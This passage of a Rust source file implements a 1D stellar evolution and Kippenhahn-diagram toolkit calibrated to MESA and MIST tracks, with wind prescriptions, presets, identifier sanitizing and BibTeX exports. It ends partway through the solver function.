//! MESA 1D Stellar Evolution & Kippenhahn Studio (`mesa_toolkit`).
//!
//! Pure-Rust, zero-external-C-dependency 1D stellar evolution and interior structure
//! engine calibrated to MESA / MIST tracks (Paxton et al. 2011, 2019; Choi et al. 2016;
//! Tout et al. 1996; Kippenhahn, Weigert & Weiss 2012), paired with reproducible
//! `inlist_project`, `run_mesa.sh`, and BibTeX exporters plus a safe, cached,
//! bounded-timeout local `MESA_DIR` / `py_mesa_reader` bridge probe.
//!
//! Physics components:
//! - Mass range 0.5–60 Msun, metallicity Z = 1e-4..0.04 (Z_sun = 0.0142, Asplund+09).
//! - Convective overshooting `f_ov` (0.000–0.050) and mixing-length `alpha_MLT` (1.0–2.5).
//! - Mass-loss prescriptions: Reimers (1975), Blocker (1995), Dutch (Vink+01 / de Jager+88),
//!   and None, with strictly monotonic mass conservation `M_core <= M(t) <= M_initial`.
//! - Exact Stefan-Boltzmann consistency `log L = 2 log R + 4 (log Teff - log T_sun)`
//!   and surface gravity `log g = log g_sun + log M - 2 log R` at every track step.
//! - Interior Kippenhahn structure zones: convective core, overshooting layer, surface
//!   convective envelope, H-burning core/shell, and He-burning core/shell.
//! - Central thermodynamic trajectory `(log Tc, log rhoc)` with degeneracy & fusion lines.

use serde::{Deserialize, Serialize};
use std::path::Path;
use std::process::Command;
use std::sync::{Mutex, OnceLock};
use std::time::{Duration, Instant};

/// Solar effective temperature [K] (IAU 2015 nominal).
pub const T_EFF_SUN_K: f64 = 5772.0;
/// log10(T_eff,sun / K).
pub const LOG_T_EFF_SUN: f64 = 3.761_326_3;
/// Solar surface gravity log10(g_sun / [cm s^-2]).
pub const LOG_G_SUN_CGS: f64 = 4.438_068;
/// Asplund et al. (2009) protosolar bulk metallicity Z_sun.
pub const Z_SUN_ASPLUND09: f64 = crate::cosmology::Z_SOLAR_ASPLUND09_PROTOSOLAR;

const INV_Z_SUN_ASPLUND09: f64 = 1.0 / Z_SUN_ASPLUND09;
const LN_10: f64 = std::f64::consts::LN_10;
const LOG10_2P2: f64 = 0.342_422_680_822_206_3;
const L_AT_2P2: f64 = -0.15 + 4.55 * LOG10_2P2 - 0.55 * LOG10_2P2 * LOG10_2P2;
const LOG10_15: f64 = 1.176_091_259_055_681_3;
const X15_MINUS_2P2: f64 = LOG10_15 - LOG10_2P2;
const L_AT_15: f64 = L_AT_2P2 + 3.92 * X15_MINUS_2P2 - 0.52 * X15_MINUS_2P2 * X15_MINUS_2P2;
const LOG10_1P3: f64 = 0.113_943_352_306_836_78;
const R_AT_1P3: f64 = -0.05 + 0.92 * LOG10_1P3;
const LOG10_3P2E4: f64 = 4.505_149_978_319_906;
const LOG10_40000: f64 = 4.602_059_991_327_962_5;
const LOG10_30: f64 = 1.477_121_254_719_662_4;
const INV_0P105: f64 = 1.0 / 0.105;
const INV_1E6: f64 = 1.0e-6;

const PROBE_TIMEOUT: Duration = Duration::from_secs(3);
const BRIDGE_CACHE_TTL: Duration = Duration::from_secs(60);

type MesaCacheEntry = (Option<std::ffi::OsString>, Instant, MesaBridgeStatus);
static MESA_BRIDGE_CACHE: OnceLock<Mutex<Option<MesaCacheEntry>>> = OnceLock::new();

/// Canonical BibTeX citations for MESA (Paxton et al. 2011, 2019).
pub const MESA_BIBTEX: &str = r#"@ARTICLE{Paxton2011ApJS..192....3P,
       author = {{Paxton}, Bill and {Bildsten}, Lars and {Dotter}, Aaron and {Herwig}, Falk and {Lesaffre}, Pierre and {Timmes}, Frank},
        title = "{Modules for Experiments in Stellar Astrophysics (MESA)}",
      journal = {\apjs},
         year = 2011,
        month = jan,
       volume = {192},
       number = {1},
          eid = {3},
        pages = {3},
          doi = {10.1088/0067-0049/192/1/3}
}

@ARTICLE{Paxton2019ApJS..243...10P,
       author = {{Paxton}, Bill and {Smolec}, R. and {Schwab}, Josiah and {Gautschy}, A. and {Bildsten}, Lars and {Cantiello}, Matteo and {Dotter}, Aaron and {Farmer}, R. and {Goldberg}, Jared A. and {Jermyn}, Adam S. and {Kanbur}, S.~M. and {Marchant}, Pablo and {Thoul}, Anne and {Townsend}, Richard H.~D. and {Wolf}, William M. and {Zhang}, Michael and {Timmes}, F.~X.},
        title = "{Modules for Experiments in Stellar Astrophysics (MESA): Pulsating Variable Stars, Rotation, Convective Boundaries, and Energy Conservation}",
      journal = {\apjs},
         year = 2019,
        month = jul,
       volume = {243},
       number = {1},
          eid = {10},
        pages = {10},
          doi = {10.3847/1538-4365/ab2241}
}"#;

use crate::math_util::finite_clamp;

/// Sanitize any user-supplied identifier strictly to `[A-Za-z0-9_-]` (max 48 chars)
/// so exported `inlist_project` and `run_mesa.sh` files are immune to injection.
pub fn sanitize_mesa_identifier(raw: &str, fallback: &str) -> String {
    let cleaned: String = raw
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || c == '_' || c == '-' {
                c
            } else {
                '_'
            }
        })
        .take(48)
        .collect();
    let trimmed = cleaned.trim_matches('_');
    if trimmed.is_empty() {
        fallback.to_string()
    } else {
        trimmed.to_string()
    }
}

/// Sanitize a version string to `[A-Za-z0-9._-]` (max 32 chars), stripping paths/newlines.
fn sanitize_version_string(raw: &str) -> Option<String> {
    let first_line = raw.lines().next()?.trim();
    let cleaned: String = first_line
        .chars()
        .filter(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))
        .take(32)
        .collect();
    if cleaned.is_empty() {
        None
    } else {
        Some(cleaned)
    }
}

// ---------------------------------------------------------------------------
// Public Types
// ---------------------------------------------------------------------------

/// Mass-loss wind prescription supported by MESA.
#[derive(Debug, Default, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum MesaWindScheme {
    /// Reimers (1975) cool giant wind.
    #[default]
    Reimers,
    /// Blocker (1995) AGB superwind (paired with Reimers on RGB).
    Blocker,
    /// Dutch hot + cool wind (Vink+01, Nugis & Lamers 2000, de Jager+88).
    Dutch,
    /// Zero mass loss (constant-mass evolutionary track).
    None,
}

impl MesaWindScheme {
    pub const fn label(self) -> &'static str {
        match self {
            Self::Reimers => "Reimers (1975)",
            Self::Blocker => "Blocker (1995) AGB",
            Self::Dutch => "Dutch (Vink+01 / de Jager+88)",
            Self::None => "None (No Mass Loss)",
        }
    }

    pub const fn mesa_cool_rgb_name(self) -> &'static str {
        match self {
            Self::Reimers | Self::Blocker => "Reimers",
            Self::Dutch => "Dutch",
            Self::None => "",
        }
    }

    pub const fn mesa_cool_agb_name(self) -> &'static str {
        match self {
            Self::Reimers => "Reimers",
            Self::Blocker => "Blocker",
            Self::Dutch => "Dutch",
            Self::None => "",
        }
    }

    pub const fn mesa_hot_name(self) -> &'static str {
        match self {
            Self::Dutch => "Dutch",
            Self::Reimers | Self::Blocker | Self::None => "",
        }
    }
}

/// Evolutionary phase label for each track step.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum MesaPhase {
    Zams,
    MainSequence,
    Subgiant,
    Rgb,
    CoreHeBurn,
    Agb,
    Supergiant,
    WolfRayet,
    WhiteDwarf,
    CoreCollapse,
}

impl MesaPhase {
    pub const fn label(self) -> &'static str {
        match self {
            Self::Zams => "ZAMS",
            Self::MainSequence => "Main Sequence",
            Self::Subgiant => "Subgiant / HG",
            Self::Rgb => "RGB",
            Self::CoreHeBurn => "Core He Burning",
            Self::Agb => "AGB",
            Self::Supergiant => "Supergiant",
            Self::WolfRayet => "Wolf-Rayet",
            Self::WhiteDwarf => "White Dwarf",
            Self::CoreCollapse => "Core Collapse",
        }
    }
}

/// Request payload for `POST /api/toolkits/mesa/run`.
#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(default)]
pub struct MesaToolkitRequest {
    /// Optional preset identifier (`solar_1msun`, `intermediate_5msun`,
    /// `massive_15msun`, `massive_40msun_wr`, `metal_poor_pop2`).
    pub preset: Option<String>,
    /// Initial ZAMS stellar mass [M_sun], clamped to [0.5, 60.0].
    pub initial_mass_msun: f64,
    /// Initial metal mass fraction Z, clamped to [1e-4, 0.04].
    pub metallicity_z: f64,
    /// Exponential convective overshooting parameter f_ov, clamped to [0.0, 0.05].
    pub overshoot_f_ov: f64,
    /// Mass-loss wind prescription.
    pub wind_scheme: MesaWindScheme,
    /// Wind scaling factor eta, clamped to [0.0, 3.0].
    pub wind_eta: f64,
    /// Mixing-length theory parameter alpha_MLT, clamped to [1.0, 2.5].
    pub mixing_length_alpha: f64,
    /// Number of evolutionary track steps, clamped to [48, 240].
    pub n_steps: usize,
    /// Project name used in exported `inlist_project` and `run_mesa.sh`.
    pub project_name: String,
}

impl Default for MesaToolkitRequest {
    fn default() -> Self {
        Self {
            preset: Some("solar_1msun".to_string()),
            initial_mass_msun: 1.0,
            metallicity_z: Z_SUN_ASPLUND09,
            overshoot_f_ov: 0.016,
            wind_scheme: MesaWindScheme::Reimers,
            wind_eta: 0.5,
            mixing_length_alpha: 1.82,
            n_steps: 140,
            project_name: "solar_1msun_mesa".to_string(),
        }
    }
}

/// Resolved, clamped configuration echoed back in [`MesaToolkitResult`].
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct MesaResolvedConfig {
    pub preset: Option<String>,
    pub initial_mass_msun: f64,
    pub metallicity_z: f64,
    pub feh_dex: f64,
    pub initial_y: f64,
    pub initial_x: f64,
    pub overshoot_f_ov: f64,
    pub wind_scheme: MesaWindScheme,
    pub wind_eta: f64,
    pub mixing_length_alpha: f64,
    pub n_steps: usize,
    pub project_name: String,
}

/// Single evolutionary model step along the 1D MESA track + Kippenhahn interior zones.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct MesaTrackPoint {
    pub model_number: usize,
    pub age_yr: f64,
    pub log_age_yr: f64,
    pub phase: MesaPhase,
    pub mass_msun: f64,
    pub he_core_mass_msun: f64,
    pub co_core_mass_msun: f64,
    pub log_l_lsun: f64,
    pub log_teff_k: f64,
    pub log_r_rsun: f64,
    pub log_g_cgs: f64,
    pub log_tc_k: f64,
    pub log_rhoc_cgs: f64,
    pub center_h1: f64,
    pub center_he4: f64,
    pub center_c12: f64,
    pub log_mdot_msun_yr: f64,
    /// Top of convective core in mass coordinate [M_sun] (0 if radiative core).
    pub conv_core_top_msun: f64,
    /// Top of convective overshooting layer [M_sun] (>= conv_core_top_msun).
    pub overshoot_top_msun: f64,
    /// Base of surface convective envelope [M_sun] (<= mass_msun).
    pub conv_env_bot_msun: f64,
    /// Lower mass boundary of active H-burning region [M_sun].
    pub h_burn_bot_msun: f64,
    /// Upper mass boundary of active H-burning region [M_sun].
    pub h_burn_top_msun: f64,
    /// Lower mass boundary of active He-burning region [M_sun].
    pub he_burn_bot_msun: f64,
    /// Upper mass boundary of active He-burning region [M_sun].
    pub he_burn_top_msun: f64,
    /// Peak nuclear energy generation rate log10(eps_nuc / [erg g^-1 s^-1]).
    pub log_eps_nuc_max: f64,
}

/// Named evolutionary milestone along the track.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct MesaPhaseMarker {
    pub id: String,
    pub label: String,
    pub step_index: usize,
    pub age_yr: f64,
    pub mass_msun: f64,
    pub log_l_lsun: f64,
    pub log_teff_k: f64,
    pub log_tc_k: f64,
    pub log_rhoc_cgs: f64,
}

/// Summary astrophysical KPIs for the evolved stellar model.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct MesaSummary {
    pub zams_log_l: f64,
    pub zams_log_teff: f64,
    pub zams_radius_rsun: f64,
    pub ms_lifetime_myr: f64,
    pub total_lifetime_myr: f64,
    pub peak_log_l: f64,
    pub max_radius_rsun: f64,
    pub final_mass_msun: f64,
    pub total_mass_lost_msun: f64,
    pub max_conv_core_frac: f64,
    pub max_log_tc_k: f64,
    pub max_log_rhoc_cgs: f64,
    pub remnant_type: String,
    pub spectral_type_zams: String,
    pub feh_dex: f64,
}

/// Full output payload returned by `POST /api/toolkits/mesa/run`.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct MesaToolkitResult {
    pub toolkit_id: String,
    pub engine_mode: String,
    pub engine_label: String,
    pub config: MesaResolvedConfig,
    pub summary: MesaSummary,
    pub track: Vec<MesaTrackPoint>,
    pub markers: Vec<MesaPhaseMarker>,
    pub inlist_project: String,
    pub run_mesa_sh: String,
    pub bibtex: String,
    /// `true` iff a real local MESA binary under `MESA_DIR` executed and produced parseable `history.data`.
    #[serde(default)]
    pub upstream_executed: bool,
    /// Optional provenance / fallback explanation (never contains raw host paths).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub upstream_note: Option<String>,
}

/// Observed or benchmark HRD target star parsed from CSV/TSV upload.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct MesaHrdTarget {
    pub label: String,
    pub log_teff_k: f64,
    pub log_l_lsun: f64,
    pub log_g_cgs: Option<f64>,
    pub age_yr: Option<f64>,
}

/// Parsed user-uploaded MESA `history.data` or observed HRD CSV/TSV dataset.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct MesaUploadResult {
    pub kind: String,
    pub engine_mode: String,
    pub engine_label: String,
    pub upstream_version: Option<String>,
    pub filename: String,
    pub columns: Vec<String>,
    pub track: Vec<MesaTrackPoint>,
    pub markers: Vec<MesaPhaseMarker>,
    pub summary: Option<MesaSummary>,
    pub targets: Vec<MesaHrdTarget>,
}

/// Read-only local MESA / `py_mesa_reader` availability status.
///
/// Security invariant: NEVER exposes `sys.executable`, `MESA_DIR`, or any raw host
/// filesystem path — reports booleans and sanitized version strings only.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct MesaBridgeStatus {
    pub toolkit_id: String,
    pub native_engine: String,
    pub native_available: bool,
    pub mesa_dir_configured: bool,
    pub mesa_version: Option<String>,
    pub python_available: bool,
    pub py_mesa_reader_available: bool,
    pub py_mesa_reader_version: Option<String>,
    pub external_bridge_ready: bool,
    pub active_mode: String,
    pub install_hint: String,
    #[serde(default)]
    pub env_group: Option<String>,
}

// ---------------------------------------------------------------------------
// Presets
// ---------------------------------------------------------------------------

/// Resolve a named stellar evolution preset into a [`MesaToolkitRequest`].
pub fn mesa_preset_request(preset_id: &str) -> Option<MesaToolkitRequest> {
    match preset_id.trim().to_ascii_lowercase().as_str() {
        "solar_1msun" | "solar" => Some(MesaToolkitRequest {
            preset: Some("solar_1msun".to_string()),
            initial_mass_msun: 1.0,
            metallicity_z: Z_SUN_ASPLUND09,
            overshoot_f_ov: 0.016,
            wind_scheme: MesaWindScheme::Reimers,
            wind_eta: 0.5,
            mixing_length_alpha: 1.82,
            n_steps: 140,
            project_name: "solar_1msun_mesa".to_string(),
        }),
        "intermediate_5msun" | "cepheid_5msun" => Some(MesaToolkitRequest {
            preset: Some("intermediate_5msun".to_string()),
            initial_mass_msun: 5.0,
            metallicity_z: Z_SUN_ASPLUND09,
            overshoot_f_ov: 0.016,
            wind_scheme: MesaWindScheme::Blocker,
            wind_eta: 0.2,
            mixing_length_alpha: 1.82,
            n_steps: 140,
            project_name: "intermediate_5msun_mesa".to_string(),
        }),
        "massive_15msun" | "rsg_15msun" => Some(MesaToolkitRequest {
            preset: Some("massive_15msun".to_string()),
            initial_mass_msun: 15.0,
            metallicity_z: Z_SUN_ASPLUND09,
            overshoot_f_ov: 0.018,
            wind_scheme: MesaWindScheme::Dutch,
            wind_eta: 0.8,
            mixing_length_alpha: 1.82,
            n_steps: 140,
            project_name: "massive_15msun_rsg".to_string(),
        }),
        "massive_40msun_wr" | "wr_40msun" => Some(MesaToolkitRequest {
            preset: Some("massive_40msun_wr".to_string()),
            initial_mass_msun: 40.0,
            metallicity_z: Z_SUN_ASPLUND09,
            overshoot_f_ov: 0.020,
            wind_scheme: MesaWindScheme::Dutch,
            wind_eta: 1.0,
            mixing_length_alpha: 1.82,
            n_steps: 140,
            project_name: "massive_40msun_wr".to_string(),
        }),
        "metal_poor_pop2" | "pop2" => Some(MesaToolkitRequest {
            preset: Some("metal_poor_pop2".to_string()),
            initial_mass_msun: 0.85,
            metallicity_z: 0.0003,
            overshoot_f_ov: 0.010,
            wind_scheme: MesaWindScheme::Reimers,
            wind_eta: 0.5,
            mixing_length_alpha: 1.82,
            n_steps: 140,
            project_name: "metal_poor_pop2_mesa".to_string(),
        }),
        _ => None,
    }
}

// ---------------------------------------------------------------------------
// Stellar Physics Helpers (Tout+96 / MIST / Kippenhahn+12 calibrated)
// ---------------------------------------------------------------------------

#[inline]
fn lerp(a: f64, b: f64, t: f64) -> f64 {
    let u = t.clamp(0.0, 1.0);
    a + (b - a) * u
}

#[inline]
fn smoothstep(t: f64) -> f64 {
    let u = t.clamp(0.0, 1.0);
    u * u * (3.0 - 2.0 * u)
}

/// ZAMS luminosity log10(L_ZAMS / L_sun) as a function of mass M [M_sun] and Z.
/// Calibrated to Tout et al. (1996) and MIST v1.2 ZAMS tracks from 0.5 to 60 M_sun.
pub fn zams_log_l_lsun(mass_msun: f64, metallicity_z: f64) -> f64 {
    let m = finite_clamp(mass_msun, 0.5, 60.0, 1.0);
    let log_m = m.log10();
    // Piecewise-smooth mass-luminosity relation anchored to MIST solar ZAMS:
    // 0.5 Msun -> -1.42, 1.0 -> -0.15, 2.0 -> 1.22, 5.0 -> 2.74, 15.0 -> 4.30, 40.0 -> 5.36, 60.0 -> 5.71
    let log_l_sol = if m <= 1.0 {
        -0.15 + 4.22 * log_m
    } else if m <= 2.2 {
        -0.15 + 4.55 * log_m - 0.55 * log_m * log_m
    } else if m <= 15.0 {
        let x = log_m - LOG10_2P2;
        L_AT_2P2 + 3.92 * x - 0.52 * x * x
    } else {
        let x = log_m - LOG10_15;
        L_AT_15 + 2.68 * x - 0.45 * x * x
    };
    // Lower metallicity reduces bound-free opacity -> brighter ZAMS
    let z_eff = if metallicity_z.is_finite() {
        metallicity_z.max(1.0e-12)
    } else {
        Z_SUN_ASPLUND09
    };
    let feh = (z_eff * INV_Z_SUN_ASPLUND09).log10().clamp(-3.0, 0.5);
    let z_shift = -0.18 * feh / (1.0 + 0.04 * m);
    let log_l_edd = log_m + LOG10_3P2E4;
    (log_l_sol + z_shift).min(log_l_edd - 0.05)
}

/// ZAMS radius log10(R_ZAMS / R_sun) as a function of mass M [M_sun] and Z.
pub fn zams_log_r_rsun(mass_msun: f64, metallicity_z: f64) -> f64 {
    let m = finite_clamp(mass_msun, 0.5, 60.0, 1.0);
    let log_m = m.log10();
    // Anchored to MIST solar ZAMS: 0.5 -> -0.34, 1.0 -> -0.05, 5.0 -> 0.41, 15.0 -> 0.69, 40.0 -> 0.93, 60.0 -> 1.03
    let log_r_sol = if m <= 1.3 {
        -0.05 + 0.92 * log_m
    } else {
        let x = log_m - LOG10_1P3;
        R_AT_1P3 + 0.59 * x + 0.015 * x * x
    };
    let z_eff = if metallicity_z.is_finite() {
        metallicity_z.max(1.0e-12)
    } else {
        Z_SUN_ASPLUND09
    };
    let feh = (z_eff * INV_Z_SUN_ASPLUND09).log10().clamp(-3.0, 0.5);
    let z_shift = 0.085 * feh;
    log_r_sol + z_shift
}

/// Exact Stefan-Boltzmann effective temperature log10(T_eff / K) from log L and log R.
#[inline]
pub fn stefan_boltzmann_log_teff(log_l_lsun: f64, log_r_rsun: f64) -> f64 {
    let l = finite_clamp(log_l_lsun, -10.0, 10.0, 0.0);
    let r = finite_clamp(log_r_rsun, -5.0, 5.0, 0.0);
    LOG_T_EFF_SUN + 0.25 * (l - 2.0 * r)
}

/// Exact surface gravity log10(g / [cm s^-2]) from mass [M_sun] and log R.
#[inline]
pub fn surface_gravity_log_g(mass_msun: f64, log_r_rsun: f64) -> f64 {
    let m = finite_clamp(mass_msun, 0.1, 300.0, 1.0);
    let r = finite_clamp(log_r_rsun, -5.0, 5.0, 0.0);
    LOG_G_SUN_CGS + m.log10() - 2.0 * r
}

/// Convective core mass fraction at ZAMS (0 for radiative cores M < 1.12 Msun,
/// rising smoothly toward ~0.72 at 60 Msun, enhanced by overshooting f_ov).
pub fn zams_conv_core_fraction(mass_msun: f64, overshoot_f_ov: f64) -> f64 {
    let m = finite_clamp(mass_msun, 0.5, 60.0, 1.0);
    if m < 1.12 {
        return 0.0;
    }
    let f_ov = finite_clamp(overshoot_f_ov, 0.0, 0.05, 0.016);
    let m_excess = (m - 1.12).max(0.0);
    let base = 0.72 * (m_excess / (m_excess + 10.5)).powf(0.62);
    let ov_boost = 1.0 + 3.2 * f_ov;
    (base * ov_boost).clamp(0.0, 0.82)
}

/// Main-sequence lifetime [yr] calibrated to MIST v1.2 tracks.
pub fn main_sequence_lifetime_yr(mass_msun: f64, metallicity_z: f64, overshoot_f_ov: f64) -> f64 {
    let m = finite_clamp(mass_msun, 0.5, 60.0, 1.0);
    let f_ov = finite_clamp(overshoot_f_ov, 0.0, 0.05, 0.016);
    let log_l_zams = zams_log_l_lsun(m, metallicity_z);
    // Average MS luminosity is ~0.20 dex brighter than ZAMS
    let l_ms = 10.0_f64.powf(log_l_zams + 0.20);
    // Base convective core fuel fraction (f_ov=0) so overshooting is applied once via ov_factor
    let base_conv_frac = zams_conv_core_fraction(m, 0.0);
    let f_fuel = 0.105 + 0.26 * base_conv_frac;
    let ov_factor = if m >= 1.12 {
        1.0 + 5.5 * f_ov
    } else {
        1.0
    };
    // Calibrated so 1 Msun solar has tau_MS ~ 9.8 Gyr, 15 Msun ~ 12.5 Myr, 40 Msun ~ 4.7 Myr
    let tau_yr = 9.3e9 * (m * f_fuel * INV_0P105) * ov_factor / l_ms;
    tau_yr.clamp(2.5e6, 1.2e11)
}

/// Final compact remnant mass [M_sun] (Cummings et al. 2018 IFMR for WD; Sukhbold+16 for NS/BH).
fn expected_remnant_mass_msun(initial_mass_msun: f64, metallicity_z: f64) -> (f64, &'static str) {
    let m = initial_mass_msun;
    if m < 8.0 {
        // Cummings+18 MIST-based IFMR
        let m_wd = if m <= 2.85 {
            0.080 * m + 0.489
        } else if m <= 3.60 {
            0.187 * m + 0.184
        } else {
            0.107 * m + 0.471
        };
        let label = if m < 0.65 {
            "He White Dwarf"
        } else if m < 6.5 {
            "CO White Dwarf"
        } else {
            "ONe White Dwarf"
        };
        (m_wd.clamp(0.45, (m * 0.92).min(1.36)), label)
    } else if m < 22.0 {
        // Core-collapse supernova -> Neutron Star
        let m_ns = 1.35 + 0.035 * (m - 8.0);
        (m_ns.clamp(1.25, 2.05), "Neutron Star (CCSN)")
    } else {
        // Massive star -> Black Hole (higher BH mass at lower Z due to weaker winds)
        let z_factor = (Z_SUN_ASPLUND09 / metallicity_z.max(1e-4)).powf(0.18).clamp(0.75, 1.55);
        let m_bh = (0.34 * m * z_factor).clamp(5.0, m * 0.85);
        (m_bh, "Black Hole (CCSN / Direct Collapse)")
    }
}

/// Spectral type classification from ZAMS effective temperature [K].
fn spectral_type_from_teff(teff_k: f64) -> &'static str {
    if teff_k >= 30_000.0 {
        "O"
    } else if teff_k >= 10_000.0 {
        "B"
    } else if teff_k >= 7_500.0 {
        "A"
    } else if teff_k >= 6_000.0 {
        "F"
    } else if teff_k >= 5_200.0 {
        "G"
    } else if teff_k >= 3_700.0 {
        "K"
    } else {
        "M"
    }
}

struct WindEvalState {
    mass_msun: f64,
    log_l_lsun: f64,
    log_r_rsun: f64,
    log_teff_k: f64,
    metallicity_z: f64,
    phase: MesaPhase,
}

/// Precomputed mass-loss wind constants hoisted outside the evolutionary track loop.
#[derive(Clone, Copy)]
struct WindEvalCache {
    scheme: MesaWindScheme,
    eta: f64,
    reimers_coeff: f64,
    blocker_agb_coeff: f64,
    dutch_hot_z_const: f64,
    dutch_cool_z_const: f64,
}

impl WindEvalCache {
    fn new(scheme: MesaWindScheme, eta: f64, metallicity_z: f64) -> Self {
        let log10_z_rel = (metallicity_z * INV_Z_SUN_ASPLUND09)
            .clamp(0.005, 3.0)
            .log10();
        Self {
            scheme,
            eta,
            reimers_coeff: 4.0e-13 * eta,
            blocker_agb_coeff: (4.83e-9 * 4.0e-13) * eta,
            dutch_hot_z_const: -6.697 + 0.85 * log10_z_rel,
            dutch_cool_z_const: -8.158 + 0.5 * log10_z_rel,
        }
    }

    #[inline]
    fn eval(&self, st: &WindEvalState) -> f64 {
        if self.scheme == MesaWindScheme::None || self.eta <= 0.0 {
            return 0.0;
        }
        let phase = st.phase;
        match self.scheme {
            MesaWindScheme::None => 0.0,
            MesaWindScheme::Reimers => {
                // Reimers (1975): 4e-13 * eta * L * R / M [Msun/yr]
                let log_lr = st.log_l_lsun.clamp(-2.5, 6.8) + st.log_r_rsun.clamp(-2.5, 3.6);
                let lr = (LN_10 * log_lr).exp();
                let base = self.reimers_coeff * lr / st.mass_msun.max(0.45);
                if phase == MesaPhase::WhiteDwarf {
                    base * 1e-4
                } else {
                    base.min(5.0e-4)
                }
            }
            MesaWindScheme::Blocker => {
                if phase == MesaPhase::WhiteDwarf {
                    return 1e-13;
                }
                let log_l_c = st.log_l_lsun.clamp(-2.5, 6.8);
                let log_r_c = st.log_r_rsun.clamp(-2.5, 3.6);
                let m = st.mass_msun.max(0.45);
                if phase == MesaPhase::Agb {
                    // Blocker (1995): 4.83e-9 * eta * L^2.7 / M^2.1 * (4e-13 * L * R / M)
                    let l37_r = (LN_10 * (3.7 * log_l_c + log_r_c)).exp();
                    let m31 = m * m * m * m.powf(0.1);
                    let blocker = self.blocker_agb_coeff * l37_r / m31;
                    blocker.min(8.0e-4)
                } else {
                    let lr = (LN_10 * (log_l_c + log_r_c)).exp();
                    (self.reimers_coeff * lr / m).min(2.0e-4)
                }
            }
            MesaWindScheme::Dutch => {
                if phase == MesaPhase::WhiteDwarf {
                    return 1e-13;
                }
                let log_teff_c = st.log_teff_k.clamp(3.3, 5.3);
                if log_teff_c >= 4.0 {
                    // Vink et al. (2001) hot OB / WR line-driven wind scaling with Z^0.85
                    let log_l_c = st.log_l_lsun.clamp(-2.5, 6.8);
                    let m = st.mass_msun.max(0.45);
                    let log_mdot = self.dutch_hot_z_const
                        + 2.194 * (log_l_c - 5.0)
                        - 1.313 * (m.log10() - LOG10_30)
                        + 0.933 * (log_teff_c - LOG10_40000);
                    let wr_boost = if phase == MesaPhase::WolfRayet { 3.5 } else { 1.0 };
                    (self.eta * wr_boost * (LN_10 * log_mdot.clamp(-11.0, -3.5)).exp()).min(5.0e-4)
                } else {
                    // de Jager et al. (1988) cool supergiant wind
                    let log_mdot =
                        1.769 * st.log_l_lsun - 1.676 * st.log_teff_k + self.dutch_cool_z_const;
                    (self.eta * (LN_10 * log_mdot.clamp(-11.0, -3.5)).exp()).min(5.0e-4)
                }
            }
        }
    }
}

/// Instantaneous mass-loss rate [M_sun / yr] for the chosen MESA wind scheme.
#[cfg_attr(not(test), allow(dead_code))]
fn compute_wind_mdot_msun_yr(
    scheme: MesaWindScheme,
    eta: f64,
    st: &WindEvalState,
) -> f64 {
    WindEvalCache::new(scheme, eta, st.metallicity_z).eval(st)
}

// ---------------------------------------------------------------------------
// Core Solver
// ---------------------------------------------------------------------------

/// Run the native Rust MESA 1D Stellar Evolution & Kippenhahn solver.
pub fn run_mesa_toolkit(req: &MesaToolkitRequest) -> MesaToolkitResult {
    // Apply preset defaults only if caller didn't override — here we clamp req directly
    // (presets are applied by callers or UI before posting, or via `mesa_preset_request`).
    let m0 = finite_clamp(req.initial_mass_msun, 0.5, 60.0, 1.0);
    let z = finite_clamp(req.metallicity_z, 1.0e-4, 0.04, Z_SUN_ASPLUND09);
    let f_ov = finite_clamp(req.overshoot_f_ov, 0.0, 0.05, 0.016);
    let wind_eta = finite_clamp(req.wind_eta, 0.0, 3.0, 0.5);
    let alpha_mlt = finite_clamp(req.mixing_length_alpha, 1.0, 2.5, 1.82);
    let n_steps = req.n_steps.clamp(48, 240);
    let project_name = sanitize_mesa_identifier(&req.project_name, "halosight_mesa_run");
    let wind_scheme = req.wind_scheme;

    let feh_dex = (z * INV_Z_SUN_ASPLUND09).log10();
    let initial_y = (0.249 + 1.5 * z).clamp(0.245, 0.34);
    let initial_x = (1.0 - initial_y - z).clamp(0.55, 0.76);
    let log_m0 = m0.log10();
    let log_l_edd = log_m0 + LOG10_3P2E4;

    let is_massive = m0 >= 8.0;
    let is_intermediate = (2.2..8.0).contains(&m0);
    let is_he_wd_progenitor = m0 < 0.65;
    let is_wr_candidate = m0 >= 25.0 && wind_scheme != MesaWindScheme::None && wind_eta >= 0.4;
    // Core convective overshooting only applies when a star has a convective core (M >= 1.12 Msun)
    let eff_f_ov = if m0 >= 1.12 { f_ov } else { 0.0 };

    let tau_ms = main_sequence_lifetime_yr(m0, z, f_ov);
    // Post-MS lifetimes as calibrated fractions of tau_MS
    let tau_sgb = tau_ms * if is_massive { 0.012 } else if is_intermediate { 0.025 } else { 0.065 };
    let tau_rgb = tau_ms * if is_massive { 0.015 } else if is_intermediate { 0.035 } else { 0.11 };
    let tau_he = tau_ms * if is_massive { 0.095 } else if is_intermediate { 0.14 } else if is_he_wd_progenitor { 0.02 } else { 0.012 };
    let tau_late = tau_ms * if is_massive { 0.012 } else { 0.025 };

    let zams_log_l = zams_log_l_lsun(m0, z);
    let zams_log_r = zams_log_r_rsun(m0, z);
    let zams_log_teff = stefan_boltzmann_log_teff(zams_log_l, zams_log_r);
    let zams_conv_frac = zams_conv_core_fraction(m0, f_ov);

    // Hayashi line log Teff shifts hotter at low Z and higher alpha_MLT
    let hayashi_log_teff = (3.56 - 0.065 * feh_dex + 0.045 * (alpha_mlt - 1.82)
        - 0.035 * log_m0.clamp(0.0, 1.8))
    .clamp(3.46, 3.74);

    // TAMS targets (overshooting only shifts TAMS when a convective core is present)
    let log_m0_tams = log_m0.clamp(-0.3, 1.8);
    let tams_log_l = zams_log_l + 0.32 + 0.14 * log_m0_tams + 2.5 * eff_f_ov;
